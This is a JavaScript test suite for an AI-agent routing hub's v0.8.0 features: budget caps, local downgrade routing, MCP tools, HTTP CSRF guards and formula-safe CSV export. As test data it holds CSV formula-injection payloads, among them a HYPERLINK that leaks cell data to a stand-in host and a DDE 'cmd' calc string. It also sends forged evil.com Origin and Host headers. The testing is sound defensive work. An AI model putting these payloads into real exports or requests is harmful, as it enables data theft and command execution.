import assert from 'node:assert/strict';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';
import vm from 'node:vm';
import { csvCell, isFormulaLike, neutralizeFormula, LEDGER_CSV_COLUMNS } from '../src/csv.mjs';
import { APP_VERSION, createHub } from '../src/hub.mjs';
import { handleMcpRequest } from '../src/mcp.mjs';
import { DEFAULT_BUDGET, evaluateBudget, recommendTier } from '../src/router.mjs';
import { startServer } from '../src/server.mjs';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(__dirname, '..');
const NEW_TOOLS = ['get_budget_status', 'configure_budget'];
const FORMULA_START_RE = /^[\s 　﻿]*[=+\-@＝＋－＠]|^[\t\r\n]/;

/** Mutable fixed clock so day/month windows are deterministic (mid-month, mid-day UTC). */
function makeClock(iso = '2026-12-15T12:00:00.000Z') {
  let t = Date.parse(iso);
  const now = () => t;
  now.set = (nextIso) => {
    t = Date.parse(nextIso);
  };
  return now;
}

function spend(hub, usd, extra = {}) {
  return hub.logSavings({ tier: 'overflow', provider: 'openrouter/qwen', actualCostUsd: usd, estimatedCloudCostUsd: usd * 10, ...extra });
}

function mcpCaller(hub) {
  let nextId = 1;
  return (name, args = {}) => {
    const res = handleMcpRequest(hub, { jsonrpc: '2.0', id: nextId++, method: 'tools/call', params: { name, arguments: args } });
    assert.ok(res.result, `tools/call ${name} returned a result (got ${JSON.stringify(res.error)})`);
    const text = res.result.content[0].text;
    let payload = null;
    try {
      payload = JSON.parse(text);
    } catch {
      payload = null;
    }
    return { isError: res.result.isError, text, payload };
  };
}

function rawHttpRequest({ port, method = 'GET', reqPath = '/', headers = {}, body = '' }) {
  return new Promise((resolve, reject) => {
    const req = http.request({ host: '127.0.0.1', port, method, path: reqPath, headers }, (res) => {
      const chunks = [];
      res.on('data', (c) => chunks.push(c));
      res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, text: Buffer.concat(chunks).toString('utf8') }));
    });
    req.on('error', reject);
    if (body) req.write(body);
    req.end();
  });
}

/** Strict RFC 4180 parser (quoted fields, doubled quotes, CRLF records). */
function parseCsv(text) {
  const rows = [];
  let row = [];
  let field = '';
  let i = 0;
  let quoted = false;
  while (i < text.length) {
    const ch = text[i];
    if (quoted) {
      if (ch === '"') {
        if (text[i + 1] === '"') {
          field += '"';
          i += 2;
          continue;
        }
        quoted = false;
        i += 1;
        continue;
      }
      field += ch;
      i += 1;
      continue;
    }
    if (ch === '"') {
      assert.equal(field, '', 'quote may only open at the start of a field');
      quoted = true;
      i += 1;
    } else if (ch === ',') {
      row.push(field);
      field = '';
      i += 1;
    } else if (ch === '\r' && text[i + 1] === '\n') {
      row.push(field);
      rows.push(row);
      row = [];
      field = '';
      i += 2;
    } else {
      assert.notEqual(ch, '\n', 'bare LF outside quotes is not RFC 4180');
      assert.notEqual(ch, '\r', 'bare CR outside quotes is not RFC 4180');
      field += ch;
      i += 1;
    }
  }
  assert.equal(quoted, false, 'unterminated quoted field');
  assert.equal(field, '', 'document must end with CRLF');
  assert.equal(row.length, 0);
  return rows;
}

function seedRoutingTeam(hub) {
  hub.checkIn({ agentId: 'lm-local', provider: 'lm-studio', costTier: 'free', tier: 'local' });
  hub.checkIn({ agentId: 'or-qwen', provider: 'openrouter', costTier: 'low', tier: 'overflow', inputCostPerM: 0.024, outputCostPerM: 0.144 });
  hub.checkIn({ agentId: 'claude-main', provider: 'claude-code', costTier: 'high', tier: 'cloud' });
}

/* ------------------------------------------------------------------------- */
/* 1. Budget calculations: ok / warning / exceeded                            */
/* ------------------------------------------------------------------------- */

test('v0.8.0 budget: getBudgetStatus computes ok → warning → exceeded with exact USD, remaining and % used', () => {
  const hub = createHub({ dbPath: ':memory:', now: makeClock() });
  try {
    const initial = hub.getBudgetStatus();
    assert.equal(initial.status, 'ok');
    assert.equal(initial.alertThresholdPct, DEFAULT_BUDGET.alertThresholdPct);
    assert.equal(initial.autoDowngradeToLocal, false);
    assert.equal(initial.daily.spentUsd, 0);

    hub.checkIn({ agentId: 'or-qwen', provider: 'openrouter', costTier: 'low', tier: 'overflow' });
    hub.setBudget({ dailyCapUsd: 1, monthlyCapUsd: 10, alertThresholdPct: 80 });

    // Local + cloud ledger rows never count against the paid overflow budget
    hub.logSavings({ tier: 'local', provider: 'lm-studio', inputTokensEst: 50000 });
    hub.logSavings({ tier: 'cloud', provider: 'claude-code', actualCostUsd: 5 });

    spend(hub, 0.5);
    let b = hub.getBudgetStatus();
    assert.equal(b.status, 'ok');
    assert.equal(b.spentTodayUsd, 0.5);
    assert.equal(b.daily.spentUsd, 0.5);
    assert.equal(b.daily.remainingUsd, 0.5);
    assert.equal(b.daily.pctUsed, 50);
    assert.equal(b.pctUsedToday, 50);
    assert.equal(b.monthly.pctUsed, 5);
    assert.equal(b.monthly.remainingUsd, 9.5);
    assert.equal(b.overflowPaused, false);
    assert.equal(b.fallbackTier, null);
    assert.deepEqual(b.alerts, []);

    const warn = spend(hub, 0.35);
    b = hub.getBudgetStatus();
    assert.equal(b.status, 'warning');
    assert.equal(b.daily.status, 'warning');
    assert.equal(b.daily.pctUsed, 85);
    assert.equal(b.daily.remainingUsd, 0.15);
    assert.equal(b.lowBudgetWarning, true);
    assert.equal(b.withinBudget, true);
    assert.match(b.alerts[0], /daily spend at 85% of the \$1\.00 cap/);
    assert.match(b.message, /^Budget alert:/);
    assert.ok(warn.budgetWarning, 'logSavings surfaces the soft alert');

    spend(hub, 0.2);
    b = hub.getBudgetStatus();
    assert.equal(b.status, 'exceeded');
    assert.equal(b.daily.status, 'exceeded');
    assert.equal(b.daily.spentUsd, 1.05);
    assert.equal(b.daily.remainingUsd, 0);
    assert.equal(b.daily.pctUsed, 105);
    assert.equal(b.monthly.status, 'ok');
    assert.equal(b.withinBudget, false);
    assert.equal(b.overflowPaused, true);
    assert.equal(b.downgradedToLocal, false);
    assert.equal(b.fallbackTier, 'cloud');

    // Raising the threshold above the current % clears the warning (but not a hard cap)
    hub.setBudget({ dailyCapUsd: 2, alertThresholdPct: 60 });
    assert.equal(hub.getBudgetStatus().status, 'ok', '1.05 / 2.00 = 52.5% < 60%');
    hub.setBudget({ alertThresholdPct: 50 });
    assert.equal(hub.getBudgetStatus().status, 'warning');

    // A cap of 0 means no cap
    hub.setBudget({ dailyCapUsd: 0, monthlyCapUsd: 0 });
    b = hub.getBudgetStatus();
    assert.equal(b.status, 'ok');
    assert.equal(b.daily.capped, false);
    assert.equal(b.daily.remainingUsd, null);
  } finally {
    hub.close();
  }
});

test('v0.8.0 budget: monthly cap uses the calendar month and older days still count', () => {
  const clock = makeClock('2026-12-02T09:00:00.000Z');
  const hub = createHub({ dbPath: ':memory:', now: clock });
  try {
    hub.setBudget({ dailyCapUsd: 0, monthlyCapUsd: 1, alertThresholdPct: 90 });
    spend(hub, 0.6);
    clock.set('2026-11-30T09:00:00.000Z');
    spend(hub, 5); // previous month: ignored
    clock.set('2026-12-20T09:00:00.000Z');
    let b = hub.getBudgetStatus();
    assert.equal(b.spentTodayUsd, 0);
    assert.equal(b.spentMonthUsd, 0.6);
    assert.equal(b.status, 'ok');
    spend(hub, 0.31);
    b = hub.getBudgetStatus();
    assert.equal(b.status, 'warning');
    assert.equal(b.monthly.pctUsed, 91);
    spend(hub, 0.09);
    b = hub.getBudgetStatus();
    assert.equal(b.status, 'exceeded');
    assert.equal(b.overMonthlyCap, true);
    assert.equal(b.monthly.remainingUsd, 0);
  } finally {
    hub.close();
  }
});

test('v0.8.0 budget: config validates, persists to SQLite settings, and round-trips through export/import', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'agentrelay-v080-'));
  const dbPath = path.join(dir, 'relay.db');
  try {
    const hub = createHub({ dbPath });
    try {
      assert.throws(() => hub.setBudget({ alertThresholdPct: 0 }), /alertThresholdPct must be between 1 and 100/);
      assert.throws(() => hub.setBudget({ alertThresholdPct: 101 }), /alertThresholdPct/);
      assert.throws(() => hub.setBudget({ dailyCapUsd: -1 }), /dailyCapUsd must be a number >= 0/);
      assert.throws(() => hub.setBudget({ autoDowngradeToLocal: 'maybe' }), /autoDowngradeToLocal must be true or false/);
      assert.equal(hub.getBudget().autoDowngradeToLocal, false, 'failed updates change nothing');

      const res = hub.setBudget({ dailyLimitUsd: 2.5, monthlyLimitUsd: 25, alertThresholdPct: 70, autoDowngradeToLocal: true, apiKey: 'sk-x' });
      assert.deepEqual(res.ignoredKeys, ['apiKey']);
      assert.equal(res.budget.dailyCapUsd, 2.5, 'dailyLimitUsd alias');
      assert.equal(res.budget.monthlyCapUsd, 25, 'monthlyLimitUsd alias');
      assert.equal(res.status.autoDowngradeToLocal, true);
    } finally {
      hub.close();
    }

    const reopened = createHub({ dbPath });
    try {
      const b = reopened.getBudget();
      assert.equal(b.dailyCapUsd, 2.5);
      assert.equal(b.monthlyCapUsd, 25);
      assert.equal(b.alertThresholdPct, 70);
      assert.equal(b.autoDowngradeToLocal, true);
      assert.equal(b.apiKey, undefined);

      const snapshot = reopened.exportConfig();
      assert.equal(snapshot.budgets.autoDowngradeToLocal, true);
      assert.equal(snapshot.budgets.alertThresholdPct, 70);

      const fresh = createHub({ dbPath: ':memory:' });
      try {
        const result = fresh.importConfig(snapshot);
        assert.equal(result.ok, true, JSON.stringify(result.errors));
        assert.equal(fresh.getBudget().autoDowngradeToLocal, true, 'boolean policy survives import (not coerced to a number)');
        assert.equal(fresh.getBudget().alertThresholdPct, 70);
      } finally {
        fresh.close();
      }
    } finally {
      reopened.close();
    }
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('v0.8.0 evaluateBudget: pure helper agrees with the hub and uses the worst cap', () => {
  const e = evaluateBudget({ budget: { dailyCapUsd: 1, monthlyCapUsd: 10, alertThresholdPct: 80 }, spentTodayUsd: 0.1, spentMonthUsd: 10 });
  assert.equal(e.daily.status, 'ok');
  assert.equal(e.monthly.status, 'exceeded');
  assert.equal(e.status, 'exceeded');
  assert.equal(e.overflowPaused, true);
  assert.equal(e.fallbackTier, 'cloud');
  const d = evaluateBudget({ budget: { dailyCapUsd: 1, autoDowngradeToLocal: true }, spentTodayUsd: 1 });
  assert.equal(d.downgradedToLocal, true);
  assert.equal(d.fallbackTier, 'local');
  assert.equal(evaluateBudget({ budget: { dailyCapUsd: 1 }, spentTodayUsd: 0.79 }).status, 'ok');
  assert.equal(evaluateBudget({ budget: { dailyCapUsd: 1 }, spentTodayUsd: 0.8 }).status, 'warning');
});

/* ------------------------------------------------------------------------- */
/* 2. autoDowngradeToLocal routing                                            */
/* ------------------------------------------------------------------------- */

test('v0.8.0 routing: autoDowngradeToLocal sends over-budget overflow work to free local Tier 1, otherwise cloud with a budget alert', () => {
  const hub = createHub({ dbPath: ':memory:', now: makeClock() });
  try {
    seedRoutingTeam(hub);
    hub.setBudget({ dailyCapUsd: 1, monthlyCapUsd: 10, alertThresholdPct: 80, autoDowngradeToLocal: false });
    const bigDoc = { title: 'Summarize the solicitation', inputChars: 60000 };

    // Within budget → Tier 2 overflow, no alert
    let rec = hub.recommendRoute(bigDoc);
    assert.equal(rec.tier, 'overflow');
    assert.equal(rec.agentId, 'or-qwen');
    assert.equal(rec.budget.status, 'ok');
    assert.equal(rec.budgetAlert, null);
    assert.equal(rec.downgradedToLocal, false);

    // Soft alert: still overflow, but alert metadata is surfaced
    spend(hub, 0.9);
    rec = hub.recommendRoute(bigDoc);
    assert.equal(rec.tier, 'overflow');
    assert.equal(rec.budgetAlert.status, 'warning');
    assert.match(rec.budgetAlert.message, /90%/);

    // Cap hit, policy OFF → Tier 3 cloud (pre-v0.8 behavior) with an exceeded alert
    spend(hub, 0.2);
    rec = hub.recommendRoute(bigDoc);
    assert.equal(rec.tier, 'cloud');
    assert.equal(rec.agentId, 'claude-main');
    assert.equal(rec.downgradedToLocal, false);
    assert.equal(rec.budget.status, 'exceeded');
    assert.equal(rec.budgetAlert.status, 'exceeded');
    assert.match(rec.budgetAlert.message, /daily cap reached.*Tier 2 is paused/);

    // Cap hit, policy ON → free local Tier 1
    hub.setBudget({ autoDowngradeToLocal: true });
    assert.equal(hub.getBudgetStatus().downgradedToLocal, true);
    assert.equal(hub.getBudgetStatus().fallbackTier, 'local');
    assert.match(hub.getBudgetStatus().message, /auto-downgraded to free local Tier 1/);
    rec = hub.recommendRoute(bigDoc);
    assert.equal(rec.tier, 'local');
    assert.equal(rec.agentId, 'lm-local');
    assert.equal(rec.downgradedToLocal, true);
    assert.equal(rec.fallback, true);
    assert.match(rec.fallbackReason, /autoDowngradeToLocal is ON/);
    assert.equal(rec.budgetAlert.downgradedToLocal, true);
    assert.equal(rec.estimate.estimatedCostUsd, 0);

    // Deep reviews downgrade too; interactive coding is never routed to Tier 1/2
    assert.equal(hub.recommendRoute({ title: 'Compliance review of the bid', taskType: 'deep_review' }).tier, 'local');
    const coding = hub.recommendRoute({ title: 'Refactor the auth module', interactive: true });
    assert.equal(coding.tier, 'cloud');
    assert.equal(coding.downgradedToLocal, false);

    // Policy ON but no local AI online → falls back to cloud and says why
    hub.checkOut({ agentId: 'lm-local' });
    rec = hub.recommendRoute(bigDoc);
    assert.equal(rec.tier, 'cloud');
    assert.equal(rec.downgradedToLocal, false);
    assert.match(rec.budgetAlert.message, /no healthy local AI/);
  } finally {
    hub.close();
  }
});

test('v0.8.0 routing: pure recommendTier downgrades when this task alone would push spend over the cap', () => {
  const agents = [
    { id: 'l', status: 'active', tier: 'local', quotaUnit: 'unlimited' },
    { id: 'o', status: 'active', tier: 'overflow', inputCostPerM: 1, outputCostPerM: 1 },
    { id: 'c', status: 'active', tier: 'cloud' },
  ];
  const task = { taskType: 'long_context', inputTokensEst: 1_000_000, outputTokensEst: 0 }; // ~$1 on overflow
  const off = recommendTier({ task, agents, budget: { dailyCapUsd: 1.5, monthlyCapUsd: 0 }, spentTodayUsd: 0.6 });
  assert.equal(off.tier, 'cloud');
  const on = recommendTier({ task, agents, budget: { dailyCapUsd: 1.5, monthlyCapUsd: 0, autoDowngradeToLocal: true }, spentTodayUsd: 0.6 });
  assert.equal(on.tier, 'local');
  assert.equal(on.downgradedToLocal, true);
});

/* ------------------------------------------------------------------------- */
/* 3. MCP tools                                                               */
/* ------------------------------------------------------------------------- */

test('v0.8.0 MCP: get_budget_status and configure_budget are listed with strict schemas and round-trip', () => {
  const hub = createHub({ dbPath: ':memory:', now: makeClock() });
  try {
    const list = handleMcpRequest(hub, { jsonrpc: '2.0', id: 1, method: 'tools/list' });
    const byName = Object.fromEntries(list.result.tools.map((t) => [t.name, t]));
    for (const name of NEW_TOOLS) {
      assert.ok(byName[name], `${name} listed`);
      assert.equal(byName[name].inputSchema.additionalProperties, false);
      assert.ok(byName[name].description.length > 40);
    }
    for (const legacy of ['get_savings_report', 'configure_zdr', 'configure_cold_start', 'relay_savings_summary']) {
      assert.ok(byName[legacy], `${legacy} preserved`);
    }
    const names = list.result.tools.map((t) => t.name);
    assert.equal(new Set(names).size, names.length);
    assert.equal(byName.configure_budget.inputSchema.properties.autoDowngradeToLocal.type, 'boolean');
    assert.equal(byName.configure_budget.inputSchema.properties.alertThresholdPct.maximum, 100);

    const call = mcpCaller(hub);
    const inspect = call('configure_budget');
    assert.equal(inspect.isError, false);
    assert.equal(inspect.payload.action, 'inspect');
    assert.equal(inspect.payload.budget.status, 'ok');

    const upd = call('configure_budget', { dailyCapUsd: 0.5, monthlyCapUsd: 5, alertThresholdPct: 75, autoDowngradeToLocal: true });
    assert.equal(upd.isError, false);
    assert.equal(upd.payload.action, 'updated');
    assert.deepEqual(upd.payload.changes.sort(), ['alertThresholdPct', 'autoDowngradeToLocal', 'dailyCapUsd', 'monthlyCapUsd']);
    assert.equal(upd.payload.budget.autoDowngradeToLocal, true);

    spend(hub, 0.4);
    let st = call('get_budget_status');
    assert.equal(st.isError, false);
    assert.equal(st.payload.status, 'warning');
    assert.equal(st.payload.spentTodayUsd, 0.4);
    assert.equal(st.payload.daily.remainingUsd, 0.1);
    assert.equal(st.payload.pctUsedToday, 80);

    spend(hub, 0.1);
    st = call('get_budget_status');
    assert.equal(st.payload.status, 'exceeded');
    assert.equal(st.payload.overflowPaused, true);
    assert.equal(st.payload.downgradedToLocal, true);
    assert.equal(st.payload.fallbackTier, 'local');

    // Invalid arguments → isError and nothing changes
    for (const bad of [
      { alertThresholdPct: 150 },
      { alertThresholdPct: 0 },
      { dailyCapUsd: -1 },
      { autoDowngradeToLocal: 'yes' },
      { dailyCapUsd: '5' },
      { surprise: 1 },
    ]) {
      const r = call('configure_budget', bad);
      assert.equal(r.isError, true, `rejects ${JSON.stringify(bad)}`);
    }
    assert.equal(call('get_budget_status', { extra: true }).isError, true);
    const after = hub.getBudget();
    assert.equal(after.dailyCapUsd, 0.5);
    assert.equal(after.alertThresholdPct, 75);
    assert.equal(after.autoDowngradeToLocal, true);
  } finally {
    hub.close();
  }
});

/* ------------------------------------------------------------------------- */
/* 4. HTTP /api/budget + CSRF guards                                          */
/* ------------------------------------------------------------------------- */

test('v0.8.0 HTTP: /api/budget GET/POST works same-origin and rejects hostile Host, Origin, Sec-Fetch-Site and Content-Type', async () => {
  const hub = createHub({ dbPath: ':memory:' });
  const srv = await startServer({ hub, host: '127.0.0.1', port: 0 });
  const json = JSON.stringify({ alertThresholdPct: 50, autoDowngradeToLocal: true });
  try {
    const get = await fetch(`${srv.url}/api/budget`);
    assert.equal(get.status, 200);
    const getBody = await get.json();
    assert.equal(getBody.budget.status, 'ok');
    assert.equal(getBody.budget.autoDowngradeToLocal, false);

    const ok = await fetch(`${srv.url}/api/budget`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', Origin: srv.url, 'Sec-Fetch-Site': 'same-origin' },
      body: JSON.stringify({ dailyCapUsd: 3, monthlyCapUsd: 30, alertThresholdPct: 90, autoDowngradeToLocal: true }),
    });
    assert.equal(ok.status, 200);
    const okBody = await ok.json();
    assert.equal(okBody.budget.dailyCapUsd, 3);
    assert.equal(okBody.budget.alertThresholdPct, 90);
    assert.equal(okBody.budget.autoDowngradeToLocal, true);

    const invalid = await fetch(`${srv.url}/api/budget`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ alertThresholdPct: 500 }),
    });
    assert.equal(invalid.status, 400);

    for (const badOrigin of ['http://evil.com', 'null', 'http://127.0.0.1:1']) {
      const r = await fetch(`${srv.url}/api/budget`, { method: 'POST', headers: { 'Content-Type': 'application/json', Origin: badOrigin }, body: json });
      assert.equal(r.status, 403, `rejects Origin ${badOrigin}`);
    }
    for (const site of ['cross-site', 'same-site']) {
      const r = await fetch(`${srv.url}/api/budget`, { method: 'POST', headers: { 'Content-Type': 'application/json', 'Sec-Fetch-Site': site }, body: json });
      assert.equal(r.status, 403, `rejects Sec-Fetch-Site ${site}`);
    }
    for (const ct of ['text/plain', 'application/x-www-form-urlencoded', 'multipart/form-data; boundary=x']) {
      const r = await fetch(`${srv.url}/api/budget`, { method: 'POST', headers: { 'Content-Type': ct }, body: json });
      assert.equal(r.status, 415, `rejects Content-Type ${ct}`);
    }
    for (const reqPath of ['/api/budget', '/api/ledger/export.csv']) {
      const rebinding = await rawHttpRequest({ port: srv.port, reqPath, headers: { Host: 'evil.com' } });
      assert.equal(rebinding.status, 403, `DNS rebinding Host rejected on ${reqPath}`);
    }
    const rebindPost = await rawHttpRequest({
      port: srv.port,
      method: 'POST',
      reqPath: '/api/budget',
      headers: { Host: 'evil.com', 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(json) },
      body: json,
    });
    assert.equal(rebindPost.status, 403);

    // None of the rejected requests changed the stored policy
    const b = hub.getBudget();
    assert.equal(b.alertThresholdPct, 90);
    assert.equal(b.dailyCapUsd, 3);
  } finally {
    await srv.close();
    hub.close();
  }
});

test('v0.8.0 HTTP: password-protected server keeps /api/budget and /api/ledger/export.csv behind auth', async () => {
  const hub = createHub({ dbPath: ':memory:' });
  const srv = await startServer({ hub, host: '127.0.0.1', port: 0, password: 'pw-v080' });
  try {
    assert.equal((await fetch(`${srv.url}/api/budget`)).status, 401);
    assert.equal((await fetch(`${srv.url}/api/ledger/export.csv`)).status, 401);
    const post = await fetch(`${srv.url}/api/budget`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ autoDowngradeToLocal: true }),
    });
    assert.equal(post.status, 401);
    assert.equal(hub.getBudget().autoDowngradeToLocal, false);

    const auth = { Authorization: 'Bearer pw-v080' };
    assert.equal((await fetch(`${srv.url}/api/budget`, { headers: auth })).status, 200);
    const csv = await fetch(`${srv.url}/api/ledger/export.csv`, { headers: auth });
    assert.equal(csv.status, 200);
    assert.equal(csv.headers.get('content-type'), 'text/csv; charset=utf-8');
  } finally {
    await srv.close();
    hub.close();
  }
});

/* ------------------------------------------------------------------------- */
/* 5. Formula-safe CSV export                                                 */
/* ------------------------------------------------------------------------- */

test('v0.8.0 CSV: neutralizeFormula / csvCell neutralize every formula trigger and RFC 4180-quote text', () => {
  const triggers = [
    '=1+1',
    '+1+1',
    '-1+1',
    '@SUM(A1)',
    '\t=1',
    '\r=1',
    '\tplain',
    '\rplain',
    '   =cmd|/C calc!A0',
    ' \t +1',
    ' =1',
    '﻿=1',
    '＝1+1',
    '＠SUM(A1)',
  ];
  for (const t of triggers) {
    assert.equal(isFormulaLike(t), true, `trigger ${JSON.stringify(t)}`);
    assert.equal(neutralizeFormula(t), `'${t}`);
    assert.ok(csvCell(t).startsWith(`"'`), `cell for ${JSON.stringify(t)} starts with a quoted apostrophe`);
  }
  for (const safe of ['hello', 'a=b', 'x-y', 'me@example', '', "'already", '1.5']) {
    assert.equal(isFormulaLike(safe), false, `safe ${JSON.stringify(safe)}`);
    assert.equal(neutralizeFormula(safe), safe);
  }
  assert.equal(csvCell('say "hi", ok'), '"say ""hi"", ok"');
  assert.equal(csvCell('line1\r\nline2'), '"line1\r\nline2"');
  assert.equal(csvCell(0.000123), '0.000123');
  assert.equal(csvCell(-2), '-2', 'numbers we computed are written bare');
  assert.equal(csvCell(null), '');
});

test('v0.8.0 CSV: GET /api/ledger/export.csv serves a formula-safe RFC 4180 attachment with correct headers', async () => {
  const hub = createHub({ dbPath: ':memory:' });
  const payloads = [
    '=HYPERLINK("http://evil.test/?leak="&A1,"Click")',
    '+1+1',
    '-2+3',
    '@SUM(A1:A9)',
    '\t=1+1',
    '\r=1+1',
    '   =cmd|\' /C calc\'!A0',
    'normal note, with "quotes"\nand a newline',
  ];
  payloads.forEach((notes, i) => {
    hub.logSavings({
      tier: i % 2 ? 'overflow' : 'local',
      provider: i === 0 ? '=2+5' : 'lm-studio',
      taskType: i === 1 ? '@routine' : 'routine',
      workspace: i === 2 ? '-ws' : 'default',
      actualCostUsd: i % 2 ? 0.001 : 0,
      notes,
    });
  });
  const srv = await startServer({ hub, host: '127.0.0.1', port: 0 });
  try {
    const res = await fetch(`${srv.url}/api/ledger/export.csv`);
    assert.equal(res.status, 200);
    assert.equal(res.headers.get('content-type'), 'text/csv; charset=utf-8');
    assert.equal(res.headers.get('content-disposition'), 'attachment; filename="agentrelay-ledger.csv"');
    assert.equal(res.headers.get('x-content-type-options'), 'nosniff');
    assert.equal(res.headers.get('cache-control'), 'no-store');
    const text = await res.text();

    const rows = parseCsv(text);
    const header = rows[0];
    assert.deepEqual(header, LEDGER_CSV_COLUMNS.map(([c]) => c));
    assert.equal(rows.length, payloads.length + 1);
    for (const row of rows) assert.equal(row.length, header.length, 'every record has the same field count');

    const col = (name) => header.indexOf(name);
    const body = rows.slice(1);
    for (const row of body) {
      for (const cell of row) {
        if (FORMULA_START_RE.test(cell)) assert.fail(`unneutralized formula cell: ${JSON.stringify(cell)}`);
      }
    }
    // Neutralized content is preserved exactly, after the apostrophe
    body.forEach((row, i) => {
      const expected = payloads[i];
      const cell = row[col('notes')];
      if (FORMULA_START_RE.test(expected)) assert.equal(cell, `'${expected}`);
      else assert.equal(cell, expected);
    });
    assert.equal(body[0][col('provider')], "'=2+5");
    assert.equal(body[1][col('task_type')], "'@routine");
    assert.equal(body[2][col('workspace')], "'-ws");
    assert.equal(body[1][col('actual_cost_usd')], '0.001');
    assert.equal(body[0][col('tier')], 'local');
    assert.equal(body[1][col('tier')], 'overflow');

    // Raw text: dangerous strings only ever appear quoted and prefixed
    assert.ok(text.includes(`"'=HYPERLINK(""http://evil.test/?leak=""&A1,""Click"")"`));
    assert.ok(!/(^|,)[=+\-@]/m.test(text.replace(/"(?:[^"]|"")*"/g, '""')), 'no bare formula field outside quotes');

    // Query filters: workspace + days
    const wsOnly = parseCsv(await (await fetch(`${srv.url}/api/ledger/export.csv?workspace=-ws`)).text());
    assert.equal(wsOnly.length, 2);
    const recent = parseCsv(await (await fetch(`${srv.url}/api/ledger/export.csv?days=1`)).text());
    assert.equal(recent.length, payloads.length + 1);

    // Hub API matches the HTTP response
    assert.equal(hub.exportLedgerCsv(), text);
  } finally {
    await srv.close();
    hub.close();
  }
});

/* ------------------------------------------------------------------------- */
/* 6. Dashboard XSS compliance                                                */
/* ------------------------------------------------------------------------- */

test('v0.8.0 dashboard: Budget Guardrails & CSV Export card uses only delegated data-action / data-change-action listeners', () => {
  const html = fs.readFileSync(path.join(ROOT, 'src', 'ui', 'index.html'), 'utf8');
  const start = html.indexOf('<section class="sheet" id="v080BudgetSection"');
  assert.ok(start > 0, 'card markup present');
  const markup = html.slice(start, html.indexOf('</section>', start));
  const scriptMatch = html.match(/<script id="v080BudgetPanelScript">([\s\S]*?)<\/script>/);
  assert.ok(scriptMatch, 'card script present');
  const script = scriptMatch[1];

  // Zero inline event handlers anywhere in the card or its script
  for (const [label, src] of [
    ['markup', markup],
    ['script', script],
  ]) {
    const inline = src.match(/\son[a-z]+\s*=\s*["'`]/gi) || [];
    assert.deepEqual(inline, [], `no inline on* handlers in v0.8.0 ${label}`);
  }
  assert.doesNotThrow(() => new vm.Script(script, { filename: 'v080BudgetPanelScript' }));

  // Delegated wiring
  for (const action of ['budget-refresh', 'budget-save']) assert.ok(markup.includes(`data-action="${action}"`), action);
  for (const action of ['budget-toggle-downgrade', 'budget-export-range']) assert.ok(markup.includes(`data-change-action="${action}"`), action);
  assert.match(script, /document\.addEventListener\('click'/);
  assert.match(script, /document\.addEventListener\('change'/);
  assert.match(markup, /href="\/api\/ledger\/export\.csv"/);

  // Dynamic values go through esc(); inline style widths are set via CSSOM, not interpolated HTML
  assert.match(script, /const esc = /);
  assert.doesNotMatch(script, /style="[^"]*\$\{/);
  assert.match(script, /bar\.style\.width = /);
  // Uses the existing JSON endpoint (CSRF-guarded) for writes
  assert.match(script, /api\('\/api\/budget', \{ method: 'POST'/);
});

/* ------------------------------------------------------------------------- */
/* 7. Version consistency                                                     */
/* ------------------------------------------------------------------------- */

test('v0.8.0 version is bumped consistently (package.json, APP_VERSION, MCP serverInfo, export, README)', () => {
  const pkg = JSON.parse(fs.readFileSync(path.join(ROOT, 'package.json'), 'utf8'));
  const [major, minor] = pkg.version.split('.').map(Number);
  assert.ok(major > 0 || minor >= 8, `version ${pkg.version} is at least 0.8.0`);
  assert.equal(APP_VERSION, pkg.version);
  assert.deepEqual(pkg.dependencies ?? {}, {}, 'still zero runtime dependencies');

  const hub = createHub({ dbPath: ':memory:' });
  try {
    const init = handleMcpRequest(hub, { jsonrpc: '2.0', id: 1, method: 'initialize', params: {} });
    assert.equal(init.result.serverInfo.version, pkg.version);
    assert.equal(hub.exportConfig().appVersion, pkg.version);
  } finally {
    hub.close();
  }

  const readme = fs.readFileSync(path.join(ROOT, 'README.md'), 'utf8');
  assert.match(readme, /## What's new in v0\.8\.0/);
  for (const name of NEW_TOOLS) assert.ok(readme.includes(`\`${name}\``), `README documents ${name}`);
  assert.ok(readme.includes('/api/ledger/export.csv'));
});
